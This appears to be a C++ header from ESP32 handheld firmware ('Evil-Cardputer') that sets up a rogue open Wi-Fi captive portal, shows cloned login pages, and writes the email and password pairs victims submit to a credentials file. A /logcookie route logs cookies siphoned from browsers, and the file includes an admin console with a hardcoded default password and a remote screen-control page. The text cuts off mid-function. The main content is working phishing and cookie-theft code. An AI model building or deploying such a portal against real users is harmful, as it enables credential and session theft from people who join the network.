#pragma once
// Standalone captive portal suite - faithful ports of V1 Start/Stop/Monitor
// Captive Portal + Change Portal + Clone & Details. Broadcasts the configured
// portal AP identity (portal_cfg::KEY_PORTAL_SSID/KEY_PORTAL_PASS, defaults
// "Evil-Cardputer"/open; distinct from the STA creds wifi_ssid/wifi_pass) and
// serves the selected /evil/sites/*.html page, capturing credentials to
// /evil/credentials.txt in the exact V1 format. Clone & Details sets the portal
// SSID. Device-agnostic: Display/Nav/key + Storage + radio only.
#include <Arduino.h>
#include <vector>
#include <WiFi.h>
#include <esp_wifi.h>
#include <cstring>
#include <WebServer.h>
#include <DNSServer.h>
#include "../../core/module.h"
#include "../../core/kernel.h"   // kernelSetBackgroundService (V1 global captive portal)
#include "../../core/list_view.h"    // shared themed card list
#include "../../core/html_render.h"  // real-page preview (renderHtmlPreview)
#include "../../core/board.h"        // board().input for the preview modal
#include "web_scan_flag.h"       // webScanRunning() shared with net_scan_full (V1 scanInProgress)
#include "../../core/storage.h"
#include "../../core/board.h"   // boardLed/boardLedOff (V1 NeoPixel capture cue)
#include "../../core/radio.h"
#include "../../core/netstore.h"
#include "../../core/theme.h"
#include "../../core/layout.h"   // responsive helpers (lay::px / lay::body / lay::title)
#include <cstring>
#include "wifi_settings.h"   // portal_cfg keys
#include "text_input.h"

// --- shared narrow-panel text clamp (defined once per TU) --------------------------
// Truncate a label/value string so it fits within [x .. width-margin] at the CURRENT font.
// On any panel >=240px wide it returns the string UNCHANGED (byte-identical rendering on
// Cardputer/Core2/CoreS3/CYD/Tab5/sticks); only a narrower panel (AWOK Mini 128) is clamped.
#ifndef EVIL_UI_FIT_HELPERS
#define EVIL_UI_FIT_HELPERS
namespace evil { namespace uifit {
inline String clampX(Display& d, String s, int x, int margin = 2) {
  if (d.width() >= 240) return s;
  int avail = d.width() - x - margin;
  while (s.length() && d.textWidth(s.c_str()) > avail) s.remove(s.length() - 1);
  return s;
}
}}  // namespace evil::uifit
#endif

namespace evil {
namespace portal_run_detail {

static WebServer* g_srv = nullptr;
static DNSServer  g_dns;
static String     g_portalPath = "/evil/sites/normal.html";
static String     g_ssid       = "FreeWiFi";
static uint32_t   g_creds      = 0;
// V1 isCaptivePortalOn: once Start brings the portal up it stays up globally (the
// Kernel pumps it) until Stop, surviving a return to the menu. portalActive() also
// gates on the AP actually being up, so if a later module tears WiFi down (e.g. an
// ESP-NOW/BLE feature) the portal reports itself gone and the pump stops on its own.
static bool g_portalActive = false;
static bool g_pendingStop  = false;   // deferred /stop-portal: tear down on the next pump
inline void pumpPortal();   // fwd (defined below)

// V1 guardAdmin(): HTTP Basic Auth gate for the ADMIN routes. User is fixed "evil"; the
// password is config key "webpassword" (V1's exact key: restoreConfigParameter("webpassword"),
// default "7h30th3r0n3"), so a V1 config.txt migrates unchanged.
// On success it stamps V1's five security headers; on failure it asks the browser to
// authenticate and the caller returns. The victim-facing/probe routes (/, /login, /logcookie,
// /siphon, /wpad.dat, OS probes, the anonymous dead-drop) are deliberately NOT gated, as in V1.
inline bool guardAdmin() {
  if (!g_srv) return false;
  String pw = storage().cfgStr("webpassword", "7h30th3r0n3");
  if (g_srv->authenticate("evil", pw.c_str())) {
    g_srv->sendHeader("Cache-Control", "no-store");
    g_srv->sendHeader("X-Content-Type-Options", "nosniff");
    g_srv->sendHeader("X-Frame-Options", "DENY");
    g_srv->sendHeader("Referrer-Policy", "no-referrer");
    g_srv->sendHeader("Permissions-Policy", "geolocation=(), microphone=(), camera=()");
    return true;
  }
  g_srv->requestAuthentication();
  return false;
}
// Side-effect-free Basic-Auth check (no header stamp, no challenge) for use inside
// streaming upload callbacks where we must decide mid-stream whether to accept the
// write; the completion handler still calls guardAdmin() to issue the 401 challenge.
inline bool adminAuthed() {
  if (!g_srv) return false;
  String pw = storage().cfgStr("webpassword", "7h30th3r0n3");
  return g_srv->authenticate("evil", pw.c_str());
}
inline bool portalActive() { return g_portalActive && (WiFi.getMode() & WIFI_MODE_AP) != 0; }

inline String portalName() {
  int s = g_portalPath.lastIndexOf('/');
  return s >= 0 ? g_portalPath.substring(s + 1) : g_portalPath;
}

// V1 saveCredentials format (same as evil_twin's).
inline void saveCreds(const String& email, const String& password) {
  fs::File f = storage().open("/evil/credentials.txt", "a");
  if (!f) return;
  f.println("-- Email -- ");    f.println(email);
  f.println("-- Password -- "); f.println(password);
  f.println("-- Portal -- ");   f.println(portalName());
  f.println("-- SSID -- ");     f.println(g_ssid);
  f.println("------------------");
  f.close();
  g_creds++;
  // V1 saveCredentials (ino:7029-7038): blue NeoPixel double-flash on capture,
  // gated by ledOn. Same blocking 2x150ms as V1 (this runs in the portal handler
  // on the main loop, not a WiFi task). boardLed honors the ledOn setting.
  for (int i = 0; i < 2; i++) { boardLed(0, 0, 255); delay(150); boardLedOff(); delay(150); }
}

// V1 served the portal page per-client (ino:5211-5234 + servePortalFileWithReplace 4888-4914):
// a victim on the AP's own 192.168.4.x subnet (default IP mode) gets the file raw, but ANY other
// client gets every literal "192.168.4.1" in the page (form action, logcookie/siphon hosts, the
// displayed IP) rewritten to the IP it can actually reach - 172.0.0.1 in Evil-Twin 172 mode, else
// the live STA IP. Without this, credential capture / the siphon break in 172 mode and whenever a
// victim arrives via the STA interface, because the page posts to an IP it cannot route to.
inline void serveFile() {
  fs::File f = storage().open(g_portalPath.c_str(), "r");
  if (!f) { g_srv->send(200, "text/html", "<h1>Portal</h1>"); return; }
  IPAddress cip = g_srv ? g_srv->client().remoteIP() : IPAddress(0, 0, 0, 0);
  int ipSel = storage().cfgInt("portal_ip_sel", 0);
  // Raw stream only when the AP IS 192.168.4.1 and the client is on that subnet (page already matches).
  if (ipSel == 0 && cip[0] == 192 && cip[1] == 168 && cip[2] == 4) {
    g_srv->streamFile(f, "text/html"); f.close(); return;
  }
  String rep;
  if (ipSel == 1 && cip[0] == 172 && cip[1] == 0 && cip[2] == 0) rep = "172.0.0.1";
  else {
    IPAddress sta = WiFi.localIP();
    rep = (sta == IPAddress(0, 0, 0, 0)) ? WiFi.softAPIP().toString() : sta.toString();  // guard no-STA
  }
  // Chunked replace, like V1 servePortalFileWithReplace (512-byte windows).
  g_srv->setContentLength(CONTENT_LENGTH_UNKNOWN);
  g_srv->send(200, "text/html", "");
  // Chunked replace with a carry so a "192.168.4.1" straddling a 512-byte boundary is not missed.
  // Each round we search the WHOLE buffer (so a needle lying fully in the tail is still replaced,
  // matching V1), then hold back only the longest trailing run that is a true *prefix* of the
  // needle (<= 10 bytes), prepending it to the next read so a straddling match completes. RAM
  // unchanged (reuses buf[513]; carry/hold are stack size_t).
  char buf[513];
  size_t carry = 0;
  while (true) {
    size_t len = f.readBytes(buf + carry, 512 - carry);
    size_t total = carry + len;
    if (total == 0) break;  // nothing left
    bool more = (len > 0) && f.available();
    buf[total] = '\0';
    String chunk(buf);
    chunk.replace("192.168.4.1", rep);
    if (!more) { g_srv->sendContent(chunk); break; }  // final chunk: emit all, never "" mid-stream
    // Retain the longest suffix of the (already-replaced) chunk that is a proper prefix of the
    // needle; a complete needle is gone, so only an incomplete tail can still complete next read.
    const char* s = chunk.c_str();
    size_t clen = chunk.length();
    size_t hold = 0, maxp = (clen < 10) ? clen : 10;  // strlen("192.168.4.1") - 1 == 10
    for (size_t p = maxp; p > 0; --p) { if (memcmp(s + clen - p, "192.168.4.1", p) == 0) { hold = p; break; } }
    if (hold) memcpy(buf, s + clen - hold, hold);  // save raw held bytes before truncating
    carry = hold;
    chunk.remove(clen - hold);                     // truncate in place, no reallocation
    if (chunk.length()) g_srv->sendContent(chunk);
  }
  f.close();
  g_srv->sendContent("");
}
// V1 createCaptivePortal captured on GET "/" only when BOTH email AND password
// were non-empty (`!email.isEmpty() && !password.isEmpty()`, ino:5203-5209). We
// run the same AND gate here, and run it on both GET "/" and POST so a portal
// page's form method can't lose the capture; each request hits one handler, so
// there is no double count.
inline void tryCapture() {
  String email = g_srv->hasArg("email") ? g_srv->arg("email") : g_srv->arg("username");
  String pass  = g_srv->arg("password");
  if (email.length() && pass.length()) saveCreds(email, pass);
}
inline void handleRoot()    { tryCapture(); serveFile(); }
inline void handleCapture() { tryCapture(); serveFile(); }
inline void handleNotFound() { handleRoot(); }

// V1 /logcookie (handleLogRequest ino:4849 + logCookiesToSD ino:4777): the tracking
// pixel the phishing page hits with document.cookie. Appends the siphoned cookies to
// /evil/cookies.log in the exact V1 format and returns a 1x1 GIF. Distinct from the
// credential capture path (/, /login).
inline void handleLogCookie() {
  if (!g_srv) return;
  String cookies = g_srv->arg("cookies");
  if (cookies.isEmpty()) { g_srv->send(204, "text/plain", ""); return; }
  String domain = g_srv->arg("domain");
  if (domain.isEmpty()) domain = "UnknownDomain";
  fs::File f = storage().open("/evil/cookies.log", "a");
  if (f) {
    f.println("Siphon Entry");
    f.println("  Domain : " + domain);
    f.println("  Cookies: " + cookies);
    f.println("----------");
    f.close();
  }
  Serial.println("[PORTAL] cookie siphon " + domain + " : " + cookies);
  static const uint8_t gif[] = {
    0x47,0x49,0x46,0x38,0x39,0x61,0x01,0x00,0x01,0x00,0x80,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x21,0xF9,0x04,0x01,0x00,0x00,0x00,0x00,0x2C,0x00,0x00,0x00,0x00,
    0x01,0x00,0x01,0x00,0x00,0x02,0x02,0x44,0x01,0x00,0x3B};
  g_srv->send_P(200, "image/gif", (PGM_P)gif, sizeof(gif));
}

// Selected captive-portal AP IP (V1 portalIpIndex / config "portal_ip_sel":
// 0 = 192.168.4.1 default, 1 = 172.0.0.1). Drives softAPConfig so Evil Twin's
// 172.0.0.1 mode is honoured.
inline IPAddress portalIP() {
  return storage().cfgInt("portal_ip_sel", 0) == 1 ? IPAddress(172, 0, 0, 1)
                                                    : IPAddress(192, 168, 4, 1);
}

// --- Shared portal control (V1 createCaptivePortal + switchDNS) ---------------
// ---- V1 remote control: /evil-menu (Admin Console) + /navigator + /nav-screen/-input ----
// Faithful ports of V1: /evil-menu serves the Admin Console dashboard (ADMIN_HTML), and
// /navigator serves the live-screen remote control (NAV_HTML), which polls /nav-screen
// (the framebuffer as raw RGB565) and POSTs /nav-input. Admin links to not-yet-ported
// sub-pages (credentials/upload/...) 404 for now; the Navigator remote control is live.
static const char NAV_HTML[] PROGMEM = R"RAWHTML(
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Evil Navigator</title>
<style>
:root{--bg:#0a0e17;--card:#0f1520;--line:#1a2435;--text:#e5e7eb;--muted:#7b8494;--accent:#6366f1;--accent2:#22d3ee;--green:#22c55e;--red:#ef4444;--yellow:#eab308}
*{box-sizing:border-box;margin:0;padding:0}
body{background:var(--bg);color:var(--text);font:14px/1.5 system-ui,-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:12px;gap:12px}
h1{font-size:18px;background:linear-gradient(135deg,var(--accent),var(--accent2));-webkit-background-clip:text;-webkit-text-fill-color:transparent;letter-spacing:.5px}
.outer{width:fit-content;max-width:100%;display:flex;flex-direction:column;gap:12px}
.top{display:flex;align-items:center;gap:14px;padding:10px 14px;background:var(--card);border:1px solid var(--line);border-radius:14px}
.top .meta{color:var(--muted);font-size:12px;margin-left:auto}
.main{display:flex;gap:12px;flex-wrap:wrap;justify-content:center}
.screen-wrap{position:relative;background:#000;border:2px solid var(--line);border-radius:12px;overflow:hidden;flex-shrink:0;width:480px;max-width:100%}
canvas{display:block;image-rendering:pixelated;width:100%;height:auto}
.overlay{position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);color:var(--accent2);font-size:13px;opacity:.7;pointer-events:none;display:none}
.controls{display:flex;flex-direction:column;gap:8px;min-width:140px}
.ctrl-group{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:10px;display:flex;flex-direction:column;gap:6px}
.ctrl-group h3{font-size:12px;color:var(--muted);text-transform:uppercase;letter-spacing:.06em;margin-bottom:4px}
.btn{display:flex;align-items:center;justify-content:center;gap:6px;padding:10px 14px;border:1px solid var(--line);border-radius:10px;background:rgba(255,255,255,.04);color:var(--text);cursor:pointer;font:inherit;font-size:13px;font-weight:500;transition:all .12s ease;user-select:none;-webkit-user-select:none}
.btn:hover{background:rgba(255,255,255,.08);border-color:rgba(255,255,255,.15);transform:translateY(-1px)}
.btn:active{transform:scale(.97);background:rgba(99,102,241,.15)}
.btn.accent{background:linear-gradient(135deg,var(--accent),#818cf8);border-color:transparent;color:#fff}
.btn.accent:hover{box-shadow:0 4px 16px rgba(99,102,241,.3)}
.btn.green{background:linear-gradient(135deg,var(--green),#4ade80);border-color:transparent;color:#0a0e17}
.btn.red{background:rgba(239,68,68,.15);border-color:var(--red);color:var(--red)}
.nav-grid{display:grid;grid-template-columns:1fr 1fr 1fr;grid-template-rows:1fr 1fr 1fr;gap:4px}
.nav-grid .btn{padding:12px 8px;font-size:16px}
.fps{position:absolute;top:6px;right:8px;background:rgba(0,0,0,.6);color:var(--accent2);font-size:11px;padding:2px 6px;border-radius:6px;pointer-events:none}
.kbd-hint{font-size:11px;color:var(--muted);text-align:center;padding:4px 0}
.vkb{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:8px;width:480px;max-width:100%}
.vkb h3{font-size:12px;color:var(--muted);text-transform:uppercase;letter-spacing:.06em;margin-bottom:6px;text-align:center}
.kr{display:flex;gap:3px;margin-bottom:3px}.kk{flex:1;padding:8px 0;border:1px solid var(--line);border-radius:6px;background:rgba(255,255,255,.06);color:var(--text);cursor:pointer;font:12px/1 system-ui;text-align:center;min-width:0;transition:all .1s;user-select:none;-webkit-user-select:none}
.kk:hover{background:rgba(255,255,255,.12);border-color:rgba(255,255,255,.18)}.kk:active{background:rgba(99,102,241,.25);transform:scale(.94)}.kk.ka{background:rgba(99,102,241,.25);border-color:var(--accent)}
.kk.sp{font-size:10px;font-weight:600;color:var(--muted)}
@media(max-width:560px){.main{flex-direction:column;align-items:center}.controls{flex-direction:row;flex-wrap:wrap;min-width:unset;width:100%}.ctrl-group{flex:1;min-width:120px}.kk{padding:6px 0;font-size:11px}}
</style>
</head>
<body>

<div class="outer">
<div class="top">
  <h1>Evil Navigator</h1>
  <span style="font-size:12px;color:var(--muted)">Screen Streaming + Remote Control</span>
  <span class="meta"><a href="/evil-menu" style="color:var(--accent2);text-decoration:none">&larr; Admin</a></span>
</div>

<div class="main">
  <div style="display:flex;flex-direction:column;align-items:center;gap:8px">
    <div class="screen-wrap">
      <canvas id="screen" width="480" height="270"></canvas>
      <div class="overlay" id="overlay">Connecting...</div>
      <div class="fps" id="fps">-- fps</div>
    </div>
    <div class="vkb"><h3>Cardputer Keyboard</h3><div id="kb"></div></div>
  </div>

  <div class="controls">
    <div style="display:flex;gap:8px">
      <div class="ctrl-group" style="flex:1">
        <h3>Navigation</h3>
        <div class="nav-grid">
          <div></div>
          <button class="btn" onclick="send('up')" title="Up (;)">&#9650;</button>
          <div></div>
          <button class="btn" onclick="send('pgup')" title="Page Up (,)">&#9664;</button>
          <button class="btn accent" onclick="send('enter')" title="Enter">OK</button>
          <button class="btn" onclick="send('pgdown')" title="Page Down (/)">&#9654;</button>
          <div></div>
          <button class="btn" onclick="send('down')" title="Down (.)">&#9660;</button>
          <div></div>
        </div>
      </div>
      <div class="ctrl-group" style="flex:1">
        <h3>Actions</h3>
        <button class="btn red" onclick="send('back')" title="Backspace">&larr; Back</button>
        <button class="btn" onclick="refreshNow()" title="Force refresh (R)">&#10227; Refresh</button>
      </div>
    </div>

    <div class="ctrl-group">
      <h3>Stream</h3>
      <button class="btn green" id="toggleBtn" onclick="toggleStream()">&#9208; Pause</button>
      <div style="display:flex;align-items:center;gap:6px;font-size:12px;color:var(--muted)">
        <label>Interval</label>
        <input type="range" id="interval" min="100" max="2000" value="1000" step="50" style="flex:1;accent-color:var(--accent)">
        <span id="intervalVal">1000ms</span>
      </div>
    </div>

    <div class="kbd-hint">
      Keyboard: &uarr;&darr; navigate &middot; Enter select &middot; Backspace back &middot; R refresh &middot; Space pause
    </div>
  </div>
</div>
</div>

<script>
const canvas = document.getElementById('screen');
const ctx = canvas.getContext('2d');
const overlay = document.getElementById('overlay');
const fpsEl = document.getElementById('fps');
const intervalSlider = document.getElementById('interval');
const intervalVal = document.getElementById('intervalVal');
const toggleBtn = document.getElementById('toggleBtn');

const SCALE = 2;
const W = 240, H = 135;
ctx.imageSmoothingEnabled = false;

let streaming = true;
let timer = null;
let frameCount = 0;
let lastFpsTime = Date.now();

function send(key) {
  fetch('/nav-input?key=' + key, {method:'POST'}).catch(()=>{});
  setTimeout(refreshNow, 80);
}

async function fetchFrame() {
  try {
    const resp = await fetch('/nav-screen', {cache:'no-store'});
    if (!resp.ok) throw new Error(resp.status);
    const buf = await resp.arrayBuffer();

    if (buf.byteLength < 4) return;

    const view = new DataView(buf);
    const w = view.getUint16(0);
    const h = view.getUint16(2);

    if (buf.byteLength < 4 + w * h * 2) return;

    const imgData = ctx.createImageData(w, h);
    const pixels = imgData.data;
    const px = new Uint16Array(buf, 4);

    for (let i = 0; i < w * h; i++) {
      const raw = px[i];
      const v = ((raw & 0xFF) << 8) | ((raw >> 8) & 0xFF);

      const r = ((v >> 11) & 0x1F) << 3;
      const g = ((v >> 5) & 0x3F) << 2;
      const b = (v & 0x1F) << 3;

      const j = i * 4;
      pixels[j]     = r | (r >> 5);
      pixels[j + 1] = g | (g >> 6);
      pixels[j + 2] = b | (b >> 5);
      pixels[j + 3] = 255;
    }

    const offscreen = new OffscreenCanvas(w, h);
    const octx = offscreen.getContext('2d');
    octx.putImageData(imgData, 0, 0);

    ctx.clearRect(0, 0, canvas.width, canvas.height);
    ctx.drawImage(offscreen, 0, 0, canvas.width, canvas.height);

    overlay.style.display = 'none';
    frameCount++;
  } catch(e) {
    overlay.style.display = 'block';
    overlay.textContent = 'Connection lost...';
  }
}

function refreshNow() {
  fetchFrame();
}

setInterval(() => {
  const now = Date.now();
  const dt = (now - lastFpsTime) / 1000;
  const fps = (frameCount / dt).toFixed(1);
  fpsEl.textContent = fps + ' fps';
  frameCount = 0;
  lastFpsTime = now;
}, 2000);

function startStream() {
  if (timer) clearInterval(timer);
  const ms = parseInt(intervalSlider.value);
  timer = setInterval(fetchFrame, ms);
  fetchFrame();
}

function stopStream() {
  if (timer) { clearInterval(timer); timer = null; }
}

function toggleStream() {
  streaming = !streaming;
  toggleBtn.textContent = streaming ? '\u23F8 Pause' : '\u25B6 Resume';
  toggleBtn.className = streaming ? 'btn green' : 'btn accent';
  if (streaming) startStream(); else stopStream();
}

intervalSlider.addEventListener('input', () => {
  intervalVal.textContent = intervalSlider.value + 'ms';
  if (streaming) startStream();
});

document.addEventListener('keydown', e => {
  const k = e.key;
  if (e.target.tagName === 'INPUT' && (k === 'ArrowUp' || k === 'ArrowDown' || k === 'ArrowLeft' || k === 'ArrowRight')) return;
  switch(k) {
    case 'ArrowUp':
      e.preventDefault(); send('up'); break;
    case 'ArrowDown':
      e.preventDefault(); send('down'); break;
    case 'Enter':
      e.preventDefault(); send('enter'); break;
    case 'Backspace':
      e.preventDefault(); send('back'); break;
    case 'PageUp':
      e.preventDefault(); send('pgup'); break;
    case 'PageDown':
      e.preventDefault(); send('pgdown'); break;
    case 'r': case 'R':
      e.preventDefault(); refreshNow(); break;
    case ' ':
      e.preventDefault(); toggleStream(); break;
    default:
      if (k.length === 1) {
        e.preventDefault();
        sc(k.charCodeAt(0));
      }
      break;
  }
  if (document.activeElement && document.activeElement !== document.body) {
    document.activeElement.blur();
  }
});

// ── Virtual Keyboard (Cardputer layout) ──
let shifted=false;
// k(normalCode,shiftCode) = regular key, s(code,label,width) = special key
function _k(n,s){return{n:n,s:s}}
function _s(c,l,w,t){return{c:c,l:l,w:w||1,t:t}}
const KB=[
[_k(96,126),_k(49,33),_k(50,64),_k(51,35),_k(52,36),_k(53,37),_k(54,94),_k(55,38),_k(56,42),_k(57,40),_k(48,41),_k(45,95),_k(61,43),_s(42,'\u232B',1.5)],
[_s(43,'Tab',1.5),_k(113,81),_k(119,87),_k(101,69),_k(114,82),_k(116,84),_k(121,89),_k(117,85),_k(105,73),_k(111,79),_k(112,80),_k(91,123),_k(93,125),_k(92,124)],
[_s(255,'Fn',1.2),_s(129,'\u21E7',1.2,'shift'),_k(97,65),_k(115,83),_k(100,68),_k(102,70),_k(103,71),_k(104,72),_k(106,74),_k(107,75),_k(108,76),_k(59,58),_k(39,34),_s(40,'\u21B5',1.2)],
[_s(128,'Ctrl',1.3),_s(0,'Opt',1),_s(130,'Alt',1),_k(122,90),_k(120,88),_k(99,67),_k(118,86),_k(98,66),_k(110,78),_k(109,77),_k(44,60),_k(46,62),_k(47,63),_s(32,'Space',2)]
];
function sc(c){fetch('/nav-input?key=char&c='+c,{method:'POST'}).catch(function(){});setTimeout(refreshNow,80);}
function buildKB(){
var el=document.getElementById('kb');el.innerHTML='';
KB.forEach(function(row){
var r=document.createElement('div');r.className='kr';
row.forEach(function(k){
var b=document.createElement('button');b.className='kk';
if(k.l!==undefined){
b.textContent=k.l;b.style.flex=k.w;b.classList.add('sp');
if(k.t==='shift'){if(shifted)b.classList.add('ka');b.onclick=function(){shifted=!shifted;buildKB();};}
else{b.onclick=function(){sc(k.c);};}
}else{
var code=shifted?k.s:k.n;
b.textContent=String.fromCharCode(code);
b.onclick=(function(cc){return function(){sc(cc);};})(code);
}
r.appendChild(b);
});el.appendChild(r);
});}
buildKB();

startStream();
</script>
</body>
</html>
)RAWHTML";

static const char ADMIN_HTML[] PROGMEM = R"RAWHTML(
<!doctype html><html lang=en><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1"><title>Admin</title><style>:root{--bg0:#0b1020;--bg1:#0f1a33;--card:rgba(255,255,255,.10);--card2:rgba(255,255,255,.14);--txt:#e9eefc;--mut:rgba(233,238,252,.72);--st:rgba(255,255,255,.14);--acc:#4c7dff;--r:16px;--sh:0 18px 60px rgba(0,0,0,.42)}@media(prefers-color-scheme:light){:root{--bg0:#f4f7ff;--bg1:#eef2ff;--card:rgba(255,255,255,.92);--card2:rgba(255,255,255,.98);--txt:#0e1730;--mut:rgba(14,23,48,.66);--st:rgba(14,23,48,.12);--sh:0 18px 60px rgba(14,23,48,.14)}}*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;padding:22px;color:var(--txt);font-family:system-ui,-apple-system,Segoe UI,Roboto,Arial;background:radial-gradient(1200px 600px at 15% 10%,rgba(76,125,255,.35),transparent 60%),radial-gradient(900px 500px at 85% 20%,rgba(40,215,198,.22),transparent 55%),linear-gradient(160deg,var(--bg0),var(--bg1))}.m{width:100%;max-width:520px;background:linear-gradient(180deg,var(--card2),var(--card));border:1px solid var(--st);border-radius:var(--r);box-shadow:var(--sh);backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);overflow:hidden}.h{padding:18px 18px 12px;border-bottom:1px solid var(--st)}.t{margin:0;font-size:18px;letter-spacing:.2px}.s{margin:5px 0 0;font-size:13px;color:var(--mut)}.g{padding:12px;display:grid;gap:10px}a.i{display:flex;justify-content:space-between;align-items:center;gap:12px;padding:12px 12px;border-radius:14px;text-decoration:none;color:var(--txt);background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.10);transition:transform .10s ease,background .15s ease,border-color .15s ease,box-shadow .15s ease;outline:none}a.i:after{content:"›";font-size:20px;opacity:.7;line-height:1}a.i:hover{transform:translateY(-1px);background:rgba(255,255,255,.10);border-color:rgba(255,255,255,.18);box-shadow:0 10px 22px rgba(0,0,0,.22)}a.i:active{transform:translateY(0) scale(.995)}a.i:focus-visible{box-shadow:0 0 0 3px rgba(76,125,255,.35),0 10px 22px rgba(0,0,0,.22);border-color:rgba(76,125,255,.55)}.k{display:flex;flex-direction:column;min-width:0}.l{font-weight:650;font-size:14px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}.p{font-size:12px;color:var(--mut);margin-top:2px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}.f{padding:10px 12px 14px;border-top:1px solid var(--st);color:var(--mut);font-size:12px;display:flex;justify-content:space-between;gap:10px;flex-wrap:wrap}@media(max-width:420px){body{padding:16px}.g{padding:10px}.p{display:none}}</style><body><div class=m><div class=h><h2 class=t>Evil Admin Console</h2><p class=s>Quick actions and monitoring</p></div><div class=g><a class=i href=/credentials><span class=k><span class=l>Credentials</span><span class=p>View and manage stored credentials</span></span></a><a class=i href=/uploadhtmlfile><span class=k><span class=l>Upload to SD</span><span class=p>Upload files to the SD card</span></span></a><a class=i href=/check-sd-file><span class=k><span class=l>Browse SD</span><span class=p>List, open, and verify SD contents</span></span></a><a class=i href=/setup-portal><span class=k><span class=l>Setup Portal</span><span class=p>Configure portal settings</span></span></a><a class=i href=/list-badusb-scripts><span class=k><span class=l>Run Script</span><span class=p>List and execute an existing script</span></span></a><a class=i href=/scan-network><span class=k><span class=l>Scan Network</span><span class=p>Fast discovery and inventory</span></span></a><a class=i href=/monitor-status><span class=k><span class=l>Monitor Status</span><span class=p>Resources, uptime, and events</span></span></a><a class=i href=/navigator><span class=k><span class=l>Navigator</span><span class=p>Live screen view and remote control</span></span></a><a class=i href=/ciw><span class=k><span class=l>CIW Zeroclick</span><span class=p>SSID injection testing framework</span></span></a><a class=i href=/tt><span class=k><span class=l>TagTinker ESL</span><span class=p>IR shelf label control and image prep</span></span></a></div><div class=f><span>WebUI v2</span><span>Responsive • Dark mode • Accessible</span></div></div></html>
)RAWHTML";

inline void handleNavigator() { if (!guardAdmin()) return; if (g_srv) g_srv->send_P(200, "text/html", NAV_HTML); }
inline void handleEvilMenu()  {
    if (!guardAdmin()) return;  /* V1 admin auth gate */ if (g_srv) g_srv->send_P(200, "text/html", ADMIN_HTML); }

// Stream the live framebuffer: 4-byte big-endian W,H header then w*h little-endian RGB565
// pixels (the panel's native readback). The browser swaps R/B (this panel reads back BGR).
inline void handleNavScreen() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  int w = boardWidth(), h = boardHeight();
  const int STRIP = 16;
  uint16_t* buf = (uint16_t*)malloc((size_t)w * STRIP * sizeof(uint16_t));
  if (!buf) { g_srv->send(500, "text/plain", "oom"); return; }
  g_srv->setContentLength(4 + (size_t)w * h * 2);
  g_srv->send(200, "application/octet-stream", "");
  uint8_t hdr[4] = { (uint8_t)(w >> 8), (uint8_t)w, (uint8_t)(h >> 8), (uint8_t)h };
  g_srv->client().write(hdr, 4);
  for (int y = 0; y < h; y += STRIP) {
    int hh = (h - y < STRIP) ? (h - y) : STRIP;
    boardReadRect(0, y, w, hh, buf);
    g_srv->client().write((const uint8_t*)buf, (size_t)w * hh * 2);
    yield();
  }
  free(buf);
}

// Remote d-pad / keyboard -> inject into the Kernel (consumed next frame by the menu or
// the running module). V1 handleNavInput key set; pgup/pgdown map to the V2 LEFT/RIGHT page jump.
inline void handleNavInput() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String key = g_srv->arg("key");
  if      (key == "up")     kernelInjectNav(Nav::UP);
  else if (key == "down")   kernelInjectNav(Nav::DOWN);
  else if (key == "left")   kernelInjectNav(Nav::LEFT);
  else if (key == "right")  kernelInjectNav(Nav::RIGHT);
  else if (key == "enter")  kernelInjectNav(Nav::SELECT);
  else if (key == "back")   kernelInjectNav(Nav::BACK);
  else if (key == "pgup")   kernelInjectNav(Nav::LEFT);
  else if (key == "pgdown") kernelInjectNav(Nav::RIGHT);
  else if (key == "char") {
    int code = g_srv->arg("c").toInt();
    if (code > 0 && code < 256) kernelInjectKey((char)code);
    else { g_srv->send(400, "text/plain", "bad code"); return; }
  } else { g_srv->send(400, "text/plain", "unknown"); return; }
  g_srv->send(200, "text/plain", "OK");
}

// ---- V1 admin sub-page: /credentials (view captured creds) ----
// Faithful port of V1 handleCredentials + its adminPage wrapper + htmlEscape. Read-only:
// parses /evil/credentials.txt (-- Email/Password/Portal/SSID -- then a "---" delimiter,
// exactly V1's saveCredentials format) into a table. Additive route - cannot affect any
// existing module. (The other Admin Console links remain to-be-ported.)
inline String htmlEscape(const String& in) {
  String out; out.reserve(in.length());
  for (size_t i = 0; i < in.length(); ++i) {
    char c = in[i];
    switch (c) {
      case '&': out += F("&amp;"); break;
      case '<': out += F("&lt;"); break;
      case '>': out += F("&gt;"); break;
      case '"': out += F("&quot;"); break;
      case '\'': out += F("&#39;"); break;
      default: out += c; break;
    }
  }
  return out;
}

inline String adminPageStart(const String &title) {
  String html;
  html += F("<!doctype html><html lang=\"en\"><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>");
  html += title;
  html += F("</title><style>");
  // Base theme (matches /admin aesthetics)
  html += F(":root{--bg0:#0b1020;--bg1:#0f1a33;--card:rgba(255,255,255,.10);--card2:rgba(255,255,255,.14);--txt:#e9eefc;--mut:rgba(233,238,252,.72);--st:rgba(255,255,255,.14);--acc:#4c7dff;--acc2:#28a745;--r:16px;--sh:0 18px 60px rgba(0,0,0,.42)}");
  html += F("@media(prefers-color-scheme:light){:root{--bg0:#f4f7ff;--bg1:#eef2ff;--card:rgba(255,255,255,.92);--card2:rgba(255,255,255,.98);--txt:#0e1730;--mut:rgba(14,23,48,.66);--st:rgba(14,23,48,.12);--sh:0 18px 60px rgba(14,23,48,.14)}}");
